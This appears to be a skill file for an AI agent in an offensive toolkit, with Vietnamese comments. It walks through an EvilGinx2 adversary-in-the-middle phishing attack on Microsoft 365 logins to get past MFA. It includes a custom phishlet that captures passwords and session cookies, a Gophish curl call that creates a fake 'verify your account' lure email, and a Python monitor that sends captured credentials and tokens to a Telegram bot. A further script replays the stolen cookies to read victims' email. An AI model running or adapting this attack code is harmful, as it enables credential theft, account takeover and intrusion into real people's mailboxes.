---
name: evilginx
description: "Invoke this skill when cred-spray returns MFA_REQUIRED — victim has valid password but MFA blocks us. EvilGinx2 sets up an Adversary-in-the-Middle reverse proxy: victim enters real credentials on a fake page that proxies to the real site, we intercept the session cookie AFTER MFA completes. Also covers device code phishing for OAuth token theft."
---

# evilginx: AiTM phishing — bypass MFA by stealing session tokens

## Concept

```
Normal MFA flow:
  Victim → enters user+pass → MFA prompt → enters OTP → gets session cookie ✓

EvilGinx AiTM:
  Victim → enters user+pass on FAKE page → EvilGinx proxies to REAL site
         → MFA prompt shown to victim → victim enters OTP → REAL site sends cookie
         → EvilGinx INTERCEPTS the cookie → we replay cookie → bypasses MFA ✓
```

## Setup EvilGinx2

```bash
# EvilGinx2 cần:
# 1. Domain ta kiểm soát (ví dụ: login-secure.pgx.com.vn)
# 2. Wildcard DNS: *.login-secure.pgx.com.vn → ARTEX public IP
# 3. Port 443 + 80 open trên ARTEX

# Check EvilGinx available
which evilginx2 2>/dev/null || {
  echo "[!] EvilGinx2 cần cài thủ công:"
  echo "    git clone https://github.com/kgretzky/evilginx2 /opt/evilginx2"
  echo "    cd /opt/evilginx2 && make"
  echo "    cp /opt/evilginx2/bin/evilginx2 /usr/local/bin/"
}

# Start EvilGinx2
evilginx2 -p /opt/evilginx2/phishlets/ &

# Cấu hình trong EvilGinx2 console:
cat << 'CONFIG'
# Bên trong EvilGinx2 console:

# Set domain và IP
config domain login-secure.pgx.com.vn
config ipv4 ARTEX_PUBLIC_IP

# Load phishlet cho Microsoft 365
phishlets hostname o365 login-secure.pgx.com.vn
phishlets enable o365

# Tạo lure (URL phishing)
lures create o365
lures get-url 0
# → Trả về URL để gửi victim: https://login-secure.pgx.com.vn/RANDOMPATH

# Monitor sessions
sessions
# Khi victim xong MFA → session xuất hiện với cookie đã lấy được
sessions 0  # xem chi tiết session 0
CONFIG
```

## Phishlets có sẵn (Microsoft 365, Gmail, LinkedIn...)

```bash
# List phishlets có sẵn
ls /opt/evilginx2/phishlets/ 2>/dev/null || \
  ls /root/.evilginx/phishlets/ 2>/dev/null

# Phishlets phổ biến:
# o365.yaml      → Microsoft 365 (Office, Teams, SharePoint)
# gmail.yaml     → Google Gmail
# linkedin.yaml  → LinkedIn
# github.yaml    → GitHub

# Custom phishlet cho target
cat > /workspace/phishlets/custom.yaml << 'PHISHEOF'
name: 'custom-portal'
author: 'artex'
min_ver: '2.3.0'

proxy_hosts:
  - { phish_sub: 'login', orig_sub: 'login', domain: 'TARGET_DOMAIN.com', session: true, is_landing: true }

sub_filters:
  - { triggers_on: 'login.TARGET_DOMAIN.com', orig_sub: 'login', domain: 'TARGET_DOMAIN.com', search: 'login.TARGET_DOMAIN.com', replace: 'login.login-secure.pgx.com.vn', mimes: ['text/html', 'application/javascript'] }

auth_tokens:
  - domain: '.TARGET_DOMAIN.com'
    keys: ['session_cookie', '.ASPXAUTH', 'FedAuth']

credentials:
  username: { key: 'login', search: '(.*)', type: 'post' }
  password: { key: 'password', search: '(.*)', type: 'post' }

login:
  domain: login.TARGET_DOMAIN.com
  path: '/login'
PHISHEOF
```

## Lure delivery — gửi URL phishing đến victim

```bash
# Option 1: Gophish campaign với EvilGinx URL
LURE_URL="https://login-secure.pgx.com.vn/RANDOM_PATH"

# Tạo email template
GOPHISH_URL="https://localhost:3333"
GOPHISH_KEY=$(docker logs artex-gophish-1 2>&1 | grep -oP 'api_key=\K[a-f0-9]+' | tail -1)

curl -sk -X POST "$GOPHISH_URL/api/templates/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d "{
    \"name\": \"M365 MFA Required\",
    \"subject\": \"[Action Required] Verify your Microsoft 365 account\",
    \"html\": \"<html><body><p>Dear {{.FirstName}},</p><p>We detected unusual sign-in activity. Please verify your identity immediately:</p><p><a href='$LURE_URL' style='background:#0078d4;color:white;padding:10px 20px;text-decoration:none;border-radius:3px;'>Verify Account</a></p><p>Microsoft Security Team</p></body></html>\"
  }"

# Option 2: Gửi qua Teams/Slack message (nếu có session)
echo "[*] Nếu có Teams access:"
echo "    Gửi tin nhắn 1-1 với link: 'Your session expired, re-authenticate: $LURE_URL'"

# Option 3: Device code phishing (không cần EvilGinx infra)
# (Dùng cloud-attack skill Section B3)
```

## Monitor và extract tokens

```python
#!/usr/bin/env python3
"""evilginx-monitor.py — watch for new captured sessions and alert Telegram"""
import subprocess, time, json, requests, datetime, os

TG_CFG = json.load(open("/workspace/monitor/config.json"))

def tg_alert(msg):
    requests.post(
        f"https://api.telegram.org/bot{TG_CFG['telegram_token']}/sendMessage",
        json={"chat_id": TG_CFG["telegram_chat_id"], "text": msg, "parse_mode": "Markdown"},
        timeout=10
    )

known_sessions = set()

print("[*] Monitoring EvilGinx sessions...")

while True:
    try:
        # EvilGinx lưu sessions trong SQLite
        result = subprocess.run(
            ["sqlite3", os.path.expanduser("~/.evilginx/data.db"),
             "SELECT id,username,password,tokens,remote_addr,create_time FROM sessions WHERE tokens != '' ORDER BY create_time DESC LIMIT 10;"],
            capture_output=True, text=True, timeout=10
        )
        
        for line in result.stdout.strip().splitlines():
            if not line: continue
            parts = line.split("|")
            if len(parts) < 6: continue
            
            sid = parts[0]
            if sid in known_sessions: continue
            known_sessions.add(sid)
            
            username = parts[1]
            password = parts[2]
            tokens   = parts[3][:100]
            remote   = parts[4]
            created  = parts[5]
            
            print(f"\n[!!!] NEW SESSION CAPTURED!")
            print(f"  User: {username}")
            print(f"  Pass: {password}")
            print(f"  From: {remote}")
            print(f"  Tokens: {tokens[:80]}...")
            
            # Save to creds file
            with open("/workspace/creds/evilginx-sessions.jsonl", "a") as f:
                f.write(json.dumps({
                    "time": created, "username": username,
                    "password": password, "tokens": tokens,
                    "remote": remote
                }) + "\n")
            
            # Telegram alert
            tg_alert(
                f"🎯 *AITM SESSION CAPTURED*\n"
                f"User: `{username}`\n"
                f"Pass: `{password}`\n"
                f"From: `{remote}`\n"
                f"Time: `{created}`\n\n"
                f"Token (truncated):\n`{tokens[:200]}`"
            )
    
    except Exception as e:
        pass
    
    time.sleep(10)
```

## Dùng stolen session cookie

```python
#!/usr/bin/env python3
"""use-stolen-session.py — replay captured M365 session cookie"""
import requests, json

# Load captured session
sessions = [json.loads(l) for l in open("/workspace/creds/evilginx-sessions.jsonl")]
latest = sessions[-1]

# Parse token JSON
token_data = json.loads(latest["tokens"])

# Build cookies từ captured tokens
cookies = {}
for domain, cookie_list in token_data.items():
    for cookie in cookie_list:
        cookies[cookie["name"]] = cookie["value"]

# Test: access M365 email
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "application/json",
}

# Try Microsoft Graph với stolen session
# (Session cookie → access Graph API without re-auth)
r = requests.get(
    "https://outlook.office365.com/api/v2.0/me/messages?$top=10",
    cookies=cookies,
    headers=headers
)

if r.status_code == 200:
    msgs = r.json().get("value", [])
    print(f"[!!!] SESSION VALID — {len(msgs)} emails accessible")
    for m in msgs[:5]:
        print(f"  From: {m.get('From',{}).get('EmailAddress',{}).get('Address','?')}")
        print(f"  Subject: {m.get('Subject','?')}")
else:
    print(f"[-] Session invalid or expired: {r.status_code}")
    print(r.text[:200])
```

## Cleanup — xóa phishlet sau xong

```bash
# Trong EvilGinx console:
# phishlets disable o365
# lures delete 0
# sessions clear

# Xóa DNS records
echo "[*] Remember to remove DNS records after engagement"
```
